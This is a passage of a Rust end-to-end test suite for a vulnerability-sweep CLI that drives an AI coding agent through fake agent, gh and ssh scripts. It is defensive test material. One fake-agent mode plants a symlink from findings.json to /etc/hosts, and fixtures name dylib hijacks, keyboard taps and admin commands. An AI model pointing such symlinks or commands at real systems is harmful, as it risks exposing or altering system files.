//! End-to-end tests of `sweep` with a fake agent, a fake login shell and no network.
//!
//! Every feed request goes to a dead proxy, so the bundle holds the inventory and no
//! advisories, and the only valid verdict is `{"findings": []}`. The fake agent's behaviour is
//! chosen by `CLAUDE_FAKE_MODE`; it counts its runs in `CLAUDE_FAKE_COUNTER`. Both carry Claude
//! Code's prefix, since a sweep passes on only the variables in its allowlist.

use std::fmt::Write as _;
use std::fs;
use std::io::Write as _;
use std::os::unix::fs::PermissionsExt as _;
use std::path::Path;
use std::path::PathBuf;
use std::process::Child;
use std::process::Command;
use std::process::Output;
use std::process::Stdio;
use std::time::Duration;
use std::time::Instant;

const FAKE_AGENT: &str = r#"#!/bin/sh
echo "path: $PATH"
# The login shell's PATH is made up; this script needs cat.
PATH=/usr/bin:/bin
n=$(cat "$CLAUDE_FAKE_COUNTER" 2>/dev/null || echo 0)
n=$((n + 1))
echo $n > "$CLAUDE_FAKE_COUNTER"
test -f PROMPT.md || { echo "no PROMPT.md in $(pwd)" >&2; exit 9; }
echo "args: $*"
# What this run was given, kept for the test: a fix's folder is deleted once it is recorded.
seen="$CLAUDE_FAKE_COUNTER.seen"
mkdir -p "$seen"
cp PROMPT.md "$seen/"
for f in fix.json fixes.json items.json; do if [ -f $f ]; then cp $f "$seen/"; fi; done
pwd > "$seen/dir"
env > "$seen/env"
echo "$*" > "$seen/args"
# A repository fix's branch, for the fake gh's pull request.
grep -o 'vigil/fix-[0-9a-f]*-[0-9T.]*Z' PROMPT.md | head -n 1 > "$CLAUDE_FAKE_COUNTER.branch"
# A Fix all reports each item on a line of results.jsonl.
report() {
  printf '{"key": "%s", "outcome": "%s", "summary": "%s"}\n' "$1" "$2" "$3" >> results.jsonl
}
# One issue about `{"$1": "$2"}`, of severity $3, naming its fix as the prompts ask.
issue() {
  printf '{"fixes": {"f": {"summary": "s", "steps": [], "commands": []}},
    "findings": [], "issues": [{"subject": {"%s": "%s"}, "severity": "%s",
    "evidence": "e", "explanation": "x", "fix": "f"}]}\n' "$1" "$2" "$3" > findings.json
}
# The first "path" in the JSON lines file $1 that ends with $2.
path() { grep -o '"path":"[^"]*'"$2"'"' "$1" | head -n 1 | cut -d'"' -f4; }
SESSION=0f8fad5b-d9cb-469f-a165-70867728950e
case "$CLAUDE_FAKE_MODE:$n" in
  ok:*) echo '{"findings": [], "issues": []}' > findings.json ;;
  issue:*)
    if [ -f github/workflows/ci.yml ]; then
      issue file github/workflows/ci.yml medium
    else
      echo '{"findings": [], "issues": []}' > findings.json
    fi ;;
  login-item:*) issue item "$(path mac/persistence.jsonl Gone.app)" low ;;
  startup-file:*) issue item "$(path mac/persistence.jsonl /\.zshrc)" high ;;
  extension:*) issue item "$(path mac/persistence.jsonl \.systemextension)" high ;;
  dylib:*) issue item "$(path mac/dylibs.jsonl /MacOS/Hijack)" medium ;;
  keyboard:*) issue keyboard "$(path mac/keyboard.jsonl /tapper)" high ;;
  browser:*) issue item "$(path mac/persistence.jsonl /Extensions/abc)" medium ;;
  retry:1) echo '{"findings": [], "issues": [], "bogus": 1}' > findings.json ;;
  resume:1|resume-lost:1|resume-silent:1)
    echo '{"findings": [], "issues": [], "bogus": 1}' > findings.json
    # Claude Code's JSON result: a retry continues its session.
    echo '{"type": "result", "result": "first", "session_id": "'"$SESSION"'",
      "modelUsage": {"m": {"inputTokens": 2, "outputTokens": 1, "costUSD": 0.25}}}' | tr -d '\n'
    echo ;;
  resume:*)
    echo '{"findings": [], "issues": []}' > findings.json
    # A resumed run reports the totals of the whole session.
    echo '{"type": "result", "result": "second", "session_id": "'"$SESSION"'",
      "modelUsage": {"m": {"inputTokens": 5, "outputTokens": 3, "costUSD": 0.75}}}' | tr -d '\n'
    echo ;;
  resume-silent:*) ;;
  resume-lost:2) echo "No conversation found with session ID: $SESSION" >&2; exit 1 ;;
  resume-lost:*) echo '{"findings": [], "issues": []}' > findings.json ;;
  retry:*) echo '{"findings": [], "issues": []}' > findings.json ;;
  bad:*) echo 'not json' > findings.json ;;
  twice:1) echo 'first answer' > findings.json ;;
  twice:*) echo 'second answer' > findings.json ;;
  link-crash:1) ln -s /etc/hosts findings.json; exit 3 ;;
  link-crash:*) echo '{"findings": [], "issues": []}' > findings.json ;;
  silent:*) ;;
  partial:*) echo '{"outcome": "partial", "summary": "half"}' > result.json ;;
  fix:*)
    echo '{"outcome": "fixed", "summary": "pinned the action",
      "pull_request": "https://github.com/o/r/pull/7"}' > result.json ;;
  push-main:*)
    echo 2222222222222222222222222222222222222222 > "$CLAUDE_FAKE_COUNTER.main"
    echo '{"outcome": "fixed", "summary": "pinned the action"}' > result.json ;;
  no-pr:*) echo '{"outcome": "fixed", "summary": "pinned the action"}' > result.json ;;
  crash:*) exit 3 ;;
  hang:*|second-hangs:2) sleep 60 & echo $! > "$CLAUDE_FAKE_COUNTER.child"; wait ;;
  second-hangs:*) echo '{"findings": [], "issues": []}' > findings.json ;;
  late-crash:*) echo '{"findings": [], "issues": []}' > findings.json; exit 3 ;;
  server-issues:*)
    if [ -f server/listening.txt ]; then
      echo '{"findings": [], "issues": [
        {"subject": {"file": "server/listening.txt"}, "severity": "high", "evidence": "e",
         "explanation": "x", "fix": {"summary": "close redis", "steps": ["bind it locally"],
         "commands": ["sudo systemctl stop redis"]}},
        {"subject": {"file": "server/system.json"}, "severity": "medium", "evidence": "e",
         "explanation": "x", "fix": {"summary": "upgrade openssl", "steps": [],
         "commands": ["sudo apt-get install --only-upgrade openssl"]}}
      ]}' > findings.json
    else
      echo '{"findings": [], "issues": []}' > findings.json
    fi ;;
  review-retry:*)
    if [ ! -f decisions.rejected.json ]; then
      set -- $(grep '^    "key": "' items.json | cut -d'"' -f4)
      printf '{"summary": "s", "items": [{"key": "%s", "decision": "fix", "reason": "r"}]}\n' \
        "$1" > decisions.json
      exit 0
    fi
    set -- $(grep '^    "key": "' items.json | cut -d'"' -f4)
    printf '{"summary": "Fix 1, dismiss 1.", "items": [
      {"key": "%s", "decision": "fix", "reason": "redis listens on all addresses"},
      {"key": "%s", "decision": "dismiss", "reason": "openssl is patched"}]}\n' \
      "$1" "$2" > decisions.json ;;
  review-fix-every:*)
    entries=""
    for k in $(grep '^    "key": "' items.json | cut -d'"' -f4); do
      entries="$entries${entries:+,}{\"key\": \"$k\", \"decision\": \"fix\", \"reason\": \"in range\"}"
    done
    printf '{"summary": "Fix every item.", "items": [%s]}\n' "$entries" > decisions.json ;;
  review:*)
    set -- $(grep '^    "key": "' items.json | cut -d'"' -f4)
    printf '{"summary": "Fix 1, dismiss 1.", "items": [
      {"key": "%s", "decision": "fix", "reason": "redis listens on all addresses"},
      {"key": "%s", "decision": "dismiss", "reason": "openssl is patched"}]}\n' \
      "$1" "$2" > decisions.json ;;
  fix-all:*)
    set -- $(grep -o '"key": "[0-9a-f]*"' fixes.json | cut -d'"' -f4)
    report "$1" fixed "stopped redis"
    echo 'not json' >> results.jsonl
    report "$2" failed "apt is locked" ;;
  fix-all-first:*)
    set -- $(grep -o '"key": "[0-9a-f]*"' fixes.json | cut -d'"' -f4)
    report "$1" fixed "stopped redis" ;;
  fix-all-hang:*)
    set -- $(grep -o '"key": "[0-9a-f]*"' fixes.json | cut -d'"' -f4)
    report "$1" fixed "stopped redis"
    sleep 60 & echo $! > "$CLAUDE_FAKE_COUNTER.child"; wait ;;
esac
"#;

/// A fake `gh`: `o/r` is a public repository with one npm dependency, one workflow and one
/// code scanning alert, whose push and update times change with every call (the fake's
/// process id); `o/missing` does not exist. Answers by the API path, its last argument. The head of `main`
/// is the one the fake agent wrote to `$CLAUDE_FAKE_COUNTER.main`, if any, and pull request 7
/// is open from the branch it read from its prompt into `main`.
const FAKE_GH: &str = r#"#!/bin/sh
PATH=/usr/bin:/bin
for last; do :; done
refuse() { echo "{\"message\":\"$2\",\"status\":\"$1\"}"; exit 1; }
case "$last" in
  repos/o/r) printf '{"default_branch":"main","private":false,"owner":{"type":"User"},
    "pushed_at":"2026-12-15T%s"}\n' $$ ;;
  repos/o/r/git/ref/heads/main)
    sha=0000000000000000000000000000000000000001
    if [ -f "$CLAUDE_FAKE_COUNTER.main" ]; then sha=$(cat "$CLAUDE_FAKE_COUNTER.main"); fi
    echo "{\"object\":{\"sha\":\"$sha\"}}" ;;
  repos/o/r/pulls/7)
    printf '{"state":"open","head":{"ref":"%s","repo":{"full_name":"o/r"}},' \
      "$(cat "$CLAUDE_FAKE_COUNTER.branch")"
    echo '"base":{"ref":"main","repo":{"full_name":"o/r"}}}' ;;
  repos/o/r/dependency-graph/sbom) echo '{"sbom":{"packages":[{"versionInfo":"4.17.20",
    "externalRefs":[{"referenceType":"purl","referenceLocator":"pkg:npm/lodash@4.17.20"}]}]}}' ;;
  repos/o/r/code-scanning/alerts*) printf '[{"number":1,"state":"open","updated_at":"%s",
    "rule":{"id":"js/xss"},"most_recent_instance":{"commit_sha":"%s"}}]\n' $$ $$ ;;
  repos/o/r/*alerts*) echo '[[]]' ;;
  repos/o/r/contents/.github/workflows) echo '[{"type":"file","name":"ci.yml"}]' ;;
  repos/o/r/contents/.github/workflows/ci.yml) echo 'on: pull_request_target' ;;
  repos/o/r/branches/main/protection) refuse 404 "Branch not protected" ;;
  repos/o/r/*) echo '{}' ;;
  *) refuse 404 "Not Found" ;;
esac
"#;

/// A fake `ssh`: `web` answers as a Debian 12 server with one OS package, one listening
/// socket and one container, whose queue, process id and uptime change with every call (the
/// fake's process id); `down` cannot be reached. The marker is on stdin's first line, `marker=<hex>`.
const FAKE_SSH: &str = r#"#!/bin/sh
while [ "$#" -gt 0 ] && [ "$1" != "--" ]; do shift; done
dest=$2
IFS= read -r first
m=${first#marker=}
case "$dest" in
  web)
    printf '%s begin os-release\nID=debian\nVERSION_ID=12\n\n%s end 0\n' "$m" "$m"
    printf '%s begin kernel\nLinux 6.1.0-28-amd64 x86_64\n%s end 0\n' "$m" "$m"
    printf '%s begin dpkg\nPackage: openssl\nStatus: install ok installed\n' "$m"
    printf 'Version: 3.0.15-1\n\n%s end 0\n' "$m"
    for part in apk rpm docker-images; do
      printf '%s begin %s\n\n%s end 127\n' "$m" "$part" "$m"
    done
    printf '%s begin listening\nNetid State Recv-Q Send-Q Local Address:Port Peer Address:Port\n' "$m"
    printf 'tcp LISTEN %s 511 0.0.0.0:6379 0.0.0.0:* users:(("redis-server",pid=%s,fd=6))\n' $$ $$
    printf '\n%s end 0\n' "$m"
    printf '%s begin docker-containers\n{"Image":"redis:7","State":"running",' "$m"
    printf '"Status":"Up %s seconds","RunningFor":"%s seconds"}\n\n%s end 0\n' $$ $$ "$m"
    ;;
  *) echo "ssh: Could not resolve hostname $dest" >&2; exit 255 ;;
esac
"#;

struct Sandbox {
    root: tempfile::TempDir,
}

impl Sandbox {
    /// A home with `bin/sw_vers`, a fake `claude`, and a fake login shell that finds it.
    fn new(config: &str) -> Self {
        let root = tempfile::tempdir().expect("a temp dir can be created");
        let sandbox = Self { root };
        fs::create_dir_all(sandbox.bin()).expect("the temp dir is writable");
        sandbox.script("bin/sw_vers", "#!/bin/sh\necho 27.2\n");
        sandbox.script("bin/gh", FAKE_GH);
        sandbox.script("bin/ssh", FAKE_SSH);
        sandbox.script("agents/claude", FAKE_AGENT);
        let claude = sandbox.path().join("agents/claude");
        sandbox.script(
            "login-shell",
            &format!(
                "#!/bin/sh\n# Called as: login-shell -lc '<script that runs command -v <agent>>'\n\
                 printf '%s\\n' __vigil_path__ /login/bin:/usr/bin \
                 __vigil_binary__\n\
                 case \"$2\" in *'command -v claude;'*) echo {} ;; esac\n\
                 echo __vigil_end__\n",
                claude.display()
            ),
        );
        let data = sandbox.path().join("data");
        fs::create_dir_all(&data).expect("the temp dir is writable");
        fs::write(data.join("config.toml"), config).expect("the temp dir is writable");
        sandbox
    }

    fn path(&self) -> &Path {
        self.root.path()
    }

    fn bin(&self) -> PathBuf {
        self.path().join("bin")
    }

    fn script(&self, rel: &str, body: &str) {
        let path = self.path().join(rel);
        fs::create_dir_all(path.parent().expect("a relative path has a parent"))
            .expect("the temp dir is writable");
        fs::write(&path, body).expect("the temp dir is writable");
        fs::set_permissions(&path, fs::Permissions::from_mode(0o755)).expect("the script exists");
    }

    fn sweep(&self, mode: &str) -> Output {
        self.cli(mode, &["sweep"])
    }

    /// Runs the CLI with `args`, the fake agent in `mode`.
    fn cli(&self, mode: &str, args: &[&str]) -> Output {
        self.command(mode)
            .args(args)
            .output()
            .expect("the test binary was built by cargo")
    }

    /// Starts the CLI with `args`, the fake agent in `mode`, and returns it once the agent has
    /// started its child: the agent writes the child's pid once both run.
    fn start_until_agent_child(&self, mode: &str, args: &[&str]) -> Child {
        let cli = self
            .command(mode)
            .args(args)
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .expect("the CLI starts");
        let deadline = Instant::now() + Duration::from_secs(60);
        while !fs::read_to_string(self.child_pid()).is_ok_and(|t| t.ends_with('\n')) {
            assert!(Instant::now() < deadline, "the fake agent never started");
            std::thread::sleep(Duration::from_millis(20));
        }
        cli
    }

    /// Where the fake agent writes the pid of the child it started.
    fn child_pid(&self) -> PathBuf {
        self.path().join("counter.child")
    }

    /// Runs `fix` with `args`, answering `answer` to its question.
    fn fix(&self, args: &[&str], answer: &str) -> Output {
        let mut child = self
            .command("fix")
            .arg("fix")
            .args(args)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .expect("the test binary was built by cargo");
        child
            .stdin
            .take()
            .expect("stdin is piped")
            .write_all(answer.as_bytes())
            .expect("the CLI reads its answer");
        child.wait_with_output().expect("the CLI finishes")
    }

    /// The CLI with the sandbox's home, tools and data directory, the fake agent in `mode`.
    fn command(&self, mode: &str) -> Command {
        let mut command = Command::new(env!("CARGO_BIN_EXE_vigil"));
        command
            .arg("--data-dir")
            .arg(self.path().join("data"))
            .env("HOME", self.path())
            // The machine's launch items and apps are not this test's: checking each item's
            // signature made every sweep seconds slower on CI (crates/core/src/inventory/host.rs,
            // `system_root`), and its apps would be components. A folder of its own: under the
            // home, its Library/LaunchAgents would be the user's too, and each agent read twice.
            .env("VIGIL_TEST_LAUNCH_ROOT", self.path().join("system"))
            // The machine's event taps are not this test's either, and checking their programs'
            // signatures would slow every sweep the same way. No file lists none.
            .env("VIGIL_TEST_EVENT_TAPS", self.path().join("event-taps.json"))
            .env("PATH", self.bin())
            .env("SHELL", self.path().join("login-shell"))
            .env("CLAUDE_FAKE_MODE", mode)
            .env("CLAUDE_FAKE_COUNTER", self.path().join("counter"))
            // Version managers are read from the sandbox's home only.
            .env_remove("NVM_DIR")
            .env_remove("FNM_DIR")
            .env_remove("VOLTA_HOME")
            .env_remove("ASDF_DATA_DIR")
            .env_remove("PYENV_ROOT")
            .env_remove("XDG_CONFIG_HOME")
            .env_remove("XDG_DATA_HOME")
            // Port 1 on loopback refuses connections, so every feed request fails at once.
            .env("ALL_PROXY", "http://127.0.0.1:1")
            .env_remove("HTTPS_PROXY")
            .env_remove("HTTP_PROXY")
            .env_remove("NO_PROXY")
            .env_remove("no_proxy");
        command
    }

    /// Runs the CLI with `args` against the sandbox's data directory.
    fn run(&self, args: &[&str]) -> Output {
        Command::new(env!("CARGO_BIN_EXE_vigil"))
            .arg("--data-dir")
            .arg(self.path().join("data"))
            .args(args)
            .output()
            .expect("the test binary was built by cargo")
    }

    /// The file `name` the fake agent's last run was given, or what it noted: `dir` (its
    /// working folder) or `env` (its environment).
    fn seen(&self, name: &str) -> String {
        fs::read_to_string(self.path().join(format!("counter.seen/{name}")))
            .expect("the fake agent ran and kept what it was given")
    }

    /// The fix folders left in the data folder: none once each run was recorded.
    fn fix_folders(&self) -> usize {
        fs::read_dir(self.path().join("data/fixes")).map_or(0, Iterator::count)
    }

    /// The path of `report.json` of `target` in the newest sweep folder.
    fn newest_report_path(&self, target: &str) -> PathBuf {
        let mut dirs: Vec<_> = fs::read_dir(self.path().join("data/sweeps"))
            .expect("a sweep wrote its folder")
            .filter_map(Result::ok)
            .map(|e| e.path())
            .filter(|p| p.is_dir())
            .collect();
        dirs.sort_by_key(|dir| {
            let name = dir
                .file_name()
                .and_then(|n| n.to_str())
                .expect("sweep folders have UTF-8 names")
                .to_owned();
            match name.split_once('-') {
                Some((stamp, n)) => (
                    stamp.to_owned(),
                    n.parse::<u32>()
                        .expect("a sweep folder suffix is the same-second count"),
                ),
                None => (name, 1),
            }
        });
        dirs.last()
            .expect("a sweep ran")
            .join(target)
            .join("report.json")
    }

    /// `report.json` of `target` in the newest sweep folder. Folder names are start times,
    /// then `-2` and so on within one second; by name alone `-10` would sort before `-9`.
    fn newest_report(&self, target: &str) -> serde_json::Value {
        json_file(&self.newest_report_path(target))
    }

    /// The key of the first issue in `target`'s newest report.
    fn issue_key(&self, target: &str) -> String {
        self.newest_report(target)["issues"][0]["key"]
            .as_str()
            .expect("an issue has a key")
            .to_owned()
    }

    /// The fix history, a record per line of `state/fixes.jsonl`.
    fn fixes(&self) -> Vec<serde_json::Value> {
        let history = fs::read_to_string(self.path().join("data/state/fixes.jsonl"))
            .expect("a fix was recorded");
        jsonl(&history)
    }

    fn runs(&self) -> String {
        fs::read_to_string(self.path().join("counter")).unwrap_or_default()
    }

    /// The single sweep folder's `mac` target.
    fn sweep_dir(&self) -> PathBuf {
        self.target_dir("mac")
    }

    /// A target's folder in the single sweep folder.
    fn target_dir(&self, target: &str) -> PathBuf {
        let sweeps = self.path().join("data/sweeps");
        let mut dirs: Vec<_> = fs::read_dir(&sweeps)
            .expect("a sweep wrote its folder")
            .filter_map(Result::ok)
            .map(|e| e.path())
            .filter(|p| p.is_dir())
            .collect();
        assert_eq!(dirs.len(), 1, "{dirs:?}");
        dirs.remove(0).join(target)
    }
}

fn text(bytes: &[u8]) -> String {
    String::from_utf8_lossy(bytes).into_owned()
}

/// The JSON file at `path`.
fn json_file(path: &Path) -> serde_json::Value {
    let text = fs::read_to_string(path).expect("the file was written");
    serde_json::from_str(&text).expect("the file is JSON")
}

/// Each line of `text` as JSON.
fn jsonl(text: &str) -> Vec<serde_json::Value> {
    text.lines()
        .map(|line| serde_json::from_str(line).expect("each line is JSON"))
        .collect()
}

/// Sends `cli` Ctrl-C and waits for it to finish.
fn interrupt(cli: Child) -> Output {
    let interrupted = Command::new("/bin/kill")
        .args(["-INT", &cli.id().to_string()])
        .status()
        .expect("kill runs");
    assert!(interrupted.success());
    cli.wait_with_output().expect("the CLI finishes")
}

#[test]
fn clean_sweep_writes_bundle_and_report() {
    let sandbox = Sandbox::new("agent = \"claude\"\n");
    let out = sandbox.sweep("ok");
    let (stdout, stderr) = (text(&out.stdout), text(&out.stderr));
    assert!(out.status.success(), "{stderr}");
    assert!(stderr.contains("listing what is installed"), "{stderr}");
    assert!(
        stderr.contains("claude is reviewing the target"),
        "{stderr}"
    );
    assert!(stderr.contains("NVD 1/1: apple:macos"), "{stderr}");
    // The feeds are unreachable, so the verdict says it covers only what was checked.
    assert!(
        stdout.contains("Nothing affected or risky was found in what was checked"),
        "{stdout}"
    );
    assert!(stdout.contains("## Not checked"), "{stdout}");
    assert!(stdout.contains("NVD product apple:macos"), "{stdout}");
    assert!(stdout.contains("CISA KEV catalog"), "{stdout}");
    assert!(
        stdout.contains("not installed, so not checked: brew"),
        "{stdout}"
    );
    assert_eq!(sandbox.runs().trim(), "1");

    let dir = sandbox.sweep_dir();
    for file in [
        "bundle/PROMPT.md",
        "bundle/inventory.jsonl",
        "bundle/advisories.jsonl",
        "bundle/findings.schema.json",
        "bundle/findings.json",
        "agent-1.log",
        "report.json",
        "report.md",
    ] {
        assert!(dir.join(file).exists(), "{file}");
    }
    let prompt = fs::read_to_string(dir.join("bundle/PROMPT.md")).unwrap();
    assert!(
        prompt.starts_with("# Vulnerability sweep: this Mac (macOS 27.2)"),
        "{prompt}"
    );
    let log = fs::read_to_string(dir.join("agent-1.log")).unwrap();
    assert!(
        log.contains("--permission-mode dontAsk"),
        "restricted: {log}"
    );
    assert!(!log.contains("dangerously"), "{log}");
    assert!(
        log.contains("path: /login/bin:/usr/bin"),
        "the login shell's PATH: {log}"
    );
    let report = json_file(&dir.join("report.json"));
    assert_eq!(report["agent"], "claude");
    assert_eq!(report["components"], 1);
    assert!(report["failure"].is_null());

    // The prompt template is now the user's to edit.
    let template = sandbox.path().join("data/prompts/sweep.md");
    assert!(fs::read_to_string(template).unwrap().contains("{{target}}"));
    assert_eq!(
        report["unchecked"]["inventory"],
        serde_json::json!([]),
        "brew not installed is no failure"
    );
}

#[test]
fn a_failed_inventory_source_is_saved_and_shown_as_not_checked() {
    let sandbox = Sandbox::new("agent = \"claude\"\n");
    let projects = sandbox.path().join("projects");
    fs::create_dir_all(projects.join("web")).unwrap();
    fs::write(projects.join("web/Cargo.lock"), "not toml [").unwrap();
    fs::write(
        sandbox.path().join("data/config.toml"),
        format!(
            "agent = \"claude\"\n[mac]\nproject_dirs = [\"{}\"]\n",
            projects.display()
        ),
    )
    .unwrap();
    sandbox.script("bin/brew", "#!/bin/sh\necho 'brew is broken' >&2\nexit 1\n");
    sandbox.script("bin/npm", "#!/bin/sh\necho 'npm is broken' >&2\nexit 2\n");
    // Without brew's casks, which of these apps a cask installed is not known.
    let apps = sandbox.path().join("system/Applications");
    fs::create_dir_all(apps.join("Any.app")).unwrap();

    let out = sandbox.sweep("ok");
    assert!(out.status.success(), "{}", text(&out.stderr));
    let report = sandbox.newest_report("mac");
    let lockfile = projects.join("web/Cargo.lock");
    assert_eq!(
        report["unchecked"]["inventory"],
        serde_json::json!([
            {"kind": "homebrew"},
            {"kind": "npm_global"},
            {"kind": "cask_apps", "path": apps},
            {"kind": "lockfile", "path": lockfile},
        ])
    );

    let out = sandbox.run(&["findings"]);
    let stdout = text(&out.stdout);
    assert!(
        stdout.contains(&format!(
            "not fully checked: Homebrew, npm global packages, app versions in {}, lockfile {}",
            apps.display(),
            lockfile.display()
        )),
        "{stdout}"
    );
}

#[test]
fn an_edited_prompt_is_used_and_the_newer_built_in_one_noted() {
    let sandbox = Sandbox::new("agent = \"claude\"\n");
    let prompts = sandbox.path().join("data/prompts");
    fs::create_dir_all(&prompts).unwrap();
    fs::write(prompts.join("sweep.md"), "Mine: {{target}}").unwrap();
    let out = sandbox.sweep("ok");
    assert!(out.status.success(), "{}", text(&out.stderr));

    let dir = sandbox.sweep_dir();
    let prompt = fs::read_to_string(dir.join("bundle/PROMPT.md")).unwrap();
    assert_eq!(prompt, "Mine: this Mac (macOS 27.2)");
    let built_in = fs::read_to_string(prompts.join("sweep.default.md")).unwrap();
    assert!(built_in.starts_with("# Vulnerability sweep:"), "{built_in}");
    let report = fs::read_to_string(dir.join("report.md")).unwrap();
    assert!(
        report.contains("prompts/sweep.md: your edited copy is used"),
        "{report}"
    );
}

#[test]
fn agent_exit_codes_decide_only_without_a_valid_file() {
    // Valid findings count even when the agent exits non-zero after writing them.
    let sandbox = Sandbox::new("agent = \"claude\"\n");
    let out = sandbox.sweep("late-crash");
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert_eq!(sandbox.runs().trim(), "1");

    // Without a file, a failing agent would fail again, so it is not retried.
    let sandbox = Sandbox::new("agent = \"claude\"\n");
    let out = sandbox.sweep("crash");
    let stderr = text(&out.stderr);
    assert!(!out.status.success(), "{stderr}");
    assert!(stderr.contains("claude exited with"), "{stderr}");
    assert!(stderr.contains("agent-1.log"), "{stderr}");
    assert_eq!(sandbox.runs().trim(), "1");
}

#[test]
fn rejected_findings_are_retried_once_with_the_problems() {
    let sandbox = Sandbox::new("agent = \"claude\"\n");
    let out = sandbox.sweep("retry");
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert!(text(&out.stderr).contains("fixing its rejected findings"));
    assert_eq!(sandbox.runs().trim(), "2");
    let dir = sandbox.sweep_dir();
    let log = fs::read_to_string(dir.join("agent-2.log")).unwrap();
    assert!(log.contains("was rejected"), "{log}");
    assert!(log.contains("unknown field"), "{log}");
    assert!(
        log.contains(
            "-p Read PROMPT.md in the current directory and follow its instructions \
                      exactly. Your findings.json was rejected"
        ),
        "without a session the retry starts afresh: {log}"
    );
    assert!(!log.contains("--resume"), "{log}");
    let rejected = fs::read_to_string(dir.join("bundle/findings.rejected.json")).unwrap();
    assert!(
        rejected.contains("bogus"),
        "the first answer is kept: {rejected}"
    );
}

/// The flags of the fake agent's run logged in `log`, from the first after the prompt.
fn flags(log: &str) -> &str {
    let from = log
        .find("--permission-mode")
        .expect("the run's arguments are logged");
    log[from..].lines().next().expect("the flags end the line")
}

#[test]
fn a_retry_continues_the_agent_session_with_the_problems_alone() {
    let sandbox = Sandbox::new("agent = \"claude\"\n");
    let out = sandbox.sweep("resume");
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert_eq!(sandbox.runs().trim(), "2");
    let dir = sandbox.sweep_dir();
    let first = fs::read_to_string(dir.join("agent-1.log")).unwrap();
    let second = fs::read_to_string(dir.join("agent-2.log")).unwrap();
    assert!(
        second.contains(
            "args: -p Your findings.json was rejected and moved to \
                         findings.rejected.json; fix these problems"
        ),
        "{second}"
    );
    assert!(second.contains("unknown field"), "{second}");
    assert!(!second.contains("PROMPT.md"), "{second}");
    assert_eq!(
        flags(&second),
        format!(
            "{} --resume 0f8fad5b-d9cb-469f-a165-70867728950e",
            flags(&first)
        ),
        "the same restricted flags, and the session"
    );
    assert!(flags(&first).contains("--permission-mode dontAsk"));
    let ledger = fs::read_to_string(sandbox.path().join("data/state/usage.jsonl")).unwrap();
    let runs: Vec<serde_json::Value> = ledger
        .lines()
        .map(|line| serde_json::from_str(line).unwrap())
        .collect();
    let used: Vec<_> = runs
        .iter()
        .map(|run| {
            let m = &run["models"]["m"];
            (
                m["input"].clone(),
                m["output"].clone(),
                m["cost_usd"].clone(),
            )
        })
        .collect();
    assert_eq!(
        used,
        [
            (2.into(), 1.into(), 0.25.into()),
            (3.into(), 2.into(), 0.5.into())
        ],
        "each run counts once, the resumed one as what it added to the session: {ledger}"
    );
}

#[test]
fn a_retry_whose_session_is_gone_starts_afresh() {
    let sandbox = Sandbox::new("agent = \"claude\"\n");
    let out = sandbox.sweep("resume-lost");
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert_eq!(sandbox.runs().trim(), "3");
    let dir = sandbox.sweep_dir();
    let resumed = fs::read_to_string(dir.join("agent-2.log")).unwrap();
    assert!(resumed.contains("--resume"), "{resumed}");
    assert!(resumed.contains("No conversation found"), "{resumed}");
    let fresh = fs::read_to_string(dir.join("agent-3.log")).unwrap();
    assert!(
        fresh.contains(
            "-p Read PROMPT.md in the current directory and follow its instructions \
                        exactly. Your findings.json was rejected"
        ),
        "{fresh}"
    );
    assert!(!fresh.contains("--resume"), "{fresh}");
}

#[test]
fn a_resumed_run_that_exits_well_without_an_answer_is_not_run_again() {
    let sandbox = Sandbox::new("agent = \"claude\"\n");
    let out = sandbox.sweep("resume-silent");
    let stderr = text(&out.stderr);
    assert!(!out.status.success(), "{stderr}");
    assert!(stderr.contains("rejected twice"), "{stderr}");
    assert_eq!(
        sandbox.runs().trim(),
        "2",
        "its session was there: no fresh run"
    );
}

#[test]
fn an_unreadable_answer_is_retried_even_after_a_failed_exit() {
    let sandbox = Sandbox::new("agent = \"claude\"\n");
    let out = sandbox.sweep("link-crash");
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert_eq!(sandbox.runs().trim(), "2");
    let log = fs::read_to_string(sandbox.sweep_dir().join("agent-2.log")).unwrap();
    assert!(
        log.contains("could not be read and was moved to findings.rejected.json"),
        "{log}"
    );
}

#[test]
fn twice_rejected_findings_keep_both_answers() {
    let sandbox = Sandbox::new("agent = \"claude\"\n");
    let out = sandbox.sweep("twice");
    assert!(!out.status.success());
    assert!(
        text(&out.stderr).contains("rejected twice"),
        "{}",
        text(&out.stderr)
    );
    let bundle = sandbox.sweep_dir().join("bundle");
    let first = fs::read_to_string(bundle.join("findings.rejected.json")).unwrap();
    assert_eq!(first.trim(), "first answer");
    let second = fs::read_to_string(bundle.join("findings.json")).unwrap();
    assert_eq!(second.trim(), "second answer");
}

#[test]
fn twice_rejected_findings_fail_the_sweep_but_keep_the_report() {
    for mode in ["bad", "silent"] {
        let sandbox = Sandbox::new("agent = \"claude\"\n");
        let out = sandbox.sweep(mode);
        let (stdout, stderr) = (text(&out.stdout), text(&out.stderr));
        assert!(!out.status.success(), "{mode}: {stderr}");
        assert!(stderr.contains("sweep incomplete"), "{mode}: {stderr}");
        assert!(stdout.contains("**No verdict:**"), "{mode}: {stdout}");
        assert!(
            !stdout.contains("Nothing affected or risky was found."),
            "{mode}: {stdout}"
        );
        assert_eq!(sandbox.runs().trim(), "2", "{mode}");
        assert!(sandbox.sweep_dir().join("report.json").exists(), "{mode}");
    }
}

#[test]
fn missing_or_unset_agent_stops_before_sweeping() {
    let sandbox = Sandbox::new("");
    let out = sandbox.sweep("ok");
    assert!(!out.status.success());
    assert!(
        text(&out.stderr).contains("no agent chosen"),
        "{}",
        text(&out.stderr)
    );

    let sandbox = Sandbox::new("agent = \"gemini\"\n");
    let out = sandbox.sweep("ok");
    assert!(!out.status.success());
    assert!(
        text(&out.stderr).contains("gemini is not installed"),
        "{}",
        text(&out.stderr)
    );
    assert!(
        !sandbox.path().join("data/sweeps").exists(),
        "nothing was swept"
    );
}

#[test]
fn github_repositories_are_swept_after_the_mac() {
    let sandbox =
        Sandbox::new("agent = \"claude\"\n\n[github]\nrepos = [\"o/r\", \"o/missing\"]\n");
    let out = sandbox.sweep("ok");
    let (stdout, stderr) = (text(&out.stdout), text(&out.stderr));
    assert!(!out.status.success(), "o/missing has no verdict: {stderr}");
    assert!(stderr.contains("sweeping github:o/r"), "{stderr}");
    assert!(
